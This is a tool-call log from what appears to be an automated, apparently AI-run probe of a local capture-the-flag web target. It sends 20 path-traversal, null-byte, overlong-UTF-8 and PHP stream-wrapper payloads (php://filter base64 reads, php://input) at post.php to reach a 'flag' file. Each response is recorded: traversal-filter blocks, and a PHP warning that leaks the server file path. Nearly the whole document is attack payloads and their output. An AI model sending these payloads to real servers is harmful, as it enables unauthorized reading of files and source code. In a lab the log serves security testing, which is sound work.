# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-15
- **Identifier**: stream_wrapper_edge_cases_fina
- **Call ID**: 3Ifpa3YwVXxM92w6bn9UIaNFJpK

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32798
concurrent: 10
delay-seconds: 0
https: "no"
max-body-size: 512
method: GET
paths: |-
    /post.php?id
    /post.php?id=.
    /post.php?id=..php
    /post.php?id=.%00
    /post.php?id=EternalBlue%0a
    /post.php?id=EternalBlue%0d%0a
    /post.php?id=.%09
    /post.php?id=EternalBlue.php
    /post.php?id=EternalBlue.php%00
    /post.php?id=.%00..%00/%00..%00/flag
    /post.php?id=..%c0%af..%c0%af..%c0%afflag
    /post.php?id=%e2%80%a4%e2%80%a4/flag
    /post.php?id=EternalBlue/..
    /post.php?id=EternalBlue/.
    /post.php?id=%00../flag
    /post.php?id=EternalBlue%00.php
    /post.php?id=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3DEternalBlue
    /post.php?id=PHP://filter/convert.base64-encode/resource=EternalBlue
    /post.php?id=Php://stdin
    /post.php?id=php%3a%2f%2finput
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 20
[info] Concurrency: 10, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [2/20] /post.php?id=. -> Status: 200, Size: 22 bytes
[info] [10/20] /post.php?id=.%00..%00/%00..%00/flag -> Status: 200, Size: 37 bytes
[info] [5/20] /post.php?id=EternalBlue%0a -> Status: 200, Size: 22 bytes
[info] [1/20] /post.php?id -> Status: 200, Size: 22 bytes
[info] [8/20] /post.php?id=EternalBlue.php -> Status: 200, Size: 22 bytes
[info] [3/20] /post.php?id=..php -> Status: 200, Size: 37 bytes
[info] [6/20] /post.php?id=EternalBlue%0d%0a -> Status: 200, Size: 22 bytes
[info] [7/20] /post.php?id=.%09 -> Status: 200, Size: 22 bytes
[info] [4/20] /post.php?id=.%00 -> Status: 200, Size: 170 bytes
[info] [9/20] /post.php?id=EternalBlue.php%00 -> Status: 200, Size: 170 bytes
[info] [11/20] /post.php?id=..%c0%af..%c0%af..%c0%afflag -> Status: 200, Size: 37 bytes
[info] [12/20] /post.php?id=%e2%80%a4%e2%80%a4/flag -> Status: 200, Size: 22 bytes
[info] [14/20] /post.php?id=EternalBlue/. -> Status: 200, Size: 22 bytes
[info] [13/20] /post.php?id=EternalBlue/.. -> Status: 200, Size: 37 bytes
[info] [15/20] /post.php?id=%00../flag -> Status: 200, Size: 37 bytes
[info] [17/20] /post.php?id=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3DEternalBlue -> Status: 200, Size: 22 bytes
[info] [16/20] /post.php?id=EternalBlue%00.php -> Status: 200, Size: 170 bytes
[info] [18/20] /post.php?id=PHP://filter/convert.base64-encode/resource=EternalBlue -> Status: 200, Size: 22 bytes
[info] [19/20] /post.php?id=Php://stdin -> Status: 200, Size: 22 bytes
[info] [20/20] /post.php?id=php%3a%2f%2finput -> Status: 200, Size: 22 bytes
[info] === Batch Request Summary ===
[info] Total: 20, Success: 20, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3451348658.txt
[info] === Batch HTTP Request Results ===
Total Requests: 20
Successful: 20
Filtered: 0
Errors: 0

--- Request #2 ---
Path: /post.php?id=.
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:38:56 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #10 ---
Path: /post.php?id=.%00..%00/%00..%00/flag
Status: 200
Size: 37 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:38:56 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 37

Directory traversal attempt detected!

--- Request #5 ---
Path: /post.php?id=EternalBlue%0a
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:38:56 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #1 ---
Path: /post.php?id
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:38:56 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #8 ---
Path: /post.php?id=EternalBlue.php
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:38:56 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #3 ---
Path: /post.php?id=..php
Status: 200
Size: 37 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:38:56 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 37

Directory traversal attempt detected!

--- Request #6 ---
Path: /post.php?id=EternalBlue%0d%0a
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:38:56 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #7 ---
Path: /post.php?id=.%09
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:38:56 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #4 ---
Path: /post.php?id=.%00
Status: 200
Size: 170 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:38:56 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 170

<br />
<b>Warning</b>:  file_exists() expects parameter 1 to be a valid path, string given in <b>/var/www/html/post.php</b> on line <b>13</b><br />
<p>Post not found.</p>

--- Request #9 ---
Path: /post.php?id=EternalBlue.php%00
Status: 200
Size: 170 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:38:56 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 170

<br />
<b>Warning</b>:  file_exists() expects parameter 1 to be a valid path, string given in <b>/var/www/html/post.php</b> on line <b>13</b><br />
<p>Post not found.</p>

--- Request #11 ---
Path: /post.php?id=..%c0%af..%c0%af..%c0%afflag
Status: 200
Size: 37 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:38:56 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 37

Directory traversal attempt detected!

--- Request #12 ---
Path: /post.php?id=%e2%80%a4%e2%80%a4/flag
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:38:56 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #14 ---
Path: /post.php?id=EternalBlue/.
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:38:56 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #13 ---
Path: /post.php?id=EternalBlue/..
Status: 200
Size: 37 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:38:56 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 37

Directory traversal attempt detected!

--- Request #15 ---
Path: /post.php?id=%00../flag
Status: 200
Size: 37 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:38:56 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 37

Directory traversal attempt detected!

--- Request #16 ---
Path: /post.php?id=EternalBlue%00.php
Status: 200
Size: 170 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:38:56 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 170

<br />
<b>Warning</b>:  file_exists() expects parameter 1 to be a valid path, string given in <b>/var/www/html/post.php</b> on line <b>13</b><br />
<p>Post not found.</p>

--- Request #17 ---
Path: /post.php?id=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3DEternalBlue
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:38:56 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #18 ---
Path: /post.php?id=PHP://filter/convert.base64-encode/resource=EternalBlue
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:38:56 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #19 ---
Path: /post.php?id=Php://stdin
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:38:56 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #20 ---
Path: /post.php?id=php%3a%2f%2finput
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:38:56 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 2      /post.php?id=.                                     200      22        
[info] 10     /post.php?id=.%00..%00/%00..%00/flag               200      37        
[info] 5      /post.php?id=EternalBlue%0a                        200      22        
[info] 1      /post.php?id                                       200      22        
[info] 8      /post.php?id=EternalBlue.php                       200      22        
[info] 3      /post.php?id=..php                                 200      37        
[info] 6      /post.php?id=EternalBlue%0d%0a                     200      22        
[info] 7      /post.php?id=.%09                                  200      22        
[info] 4      /post.php?id=.%00                                  200      170       
[info] 9      /post.php?id=EternalBlue.php%00                    200      170       
[info] 11     /post.php?id=..%c0%af..%c0%af..%c0%afflag          200      37        
[info] 12     /post.php?id=%e2%80%a4%e2%80%a4/flag               200      22        
[info] 14     /post.php?id=EternalBlue/.                         200      22        
[info] 13     /post.php?id=EternalBlue/..                        200      37        
[info] 15     /post.php?id=%00../flag                            200      37        
[info] 16     /post.php?id=EternalBlue%00.php                    200      170       
[info] 17     /post.php?id=php%3A%2F%2Ffilter%2Fread%3Dconv...   200      22        
[info] 18     /post.php?id=PHP://filter/convert.base64-enco...   200      22        
[info] 19     /post.php?id=Php://stdin                           200      22        
[info] 20     /post.php?id=php%3a%2f%2finput                     200      22        
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
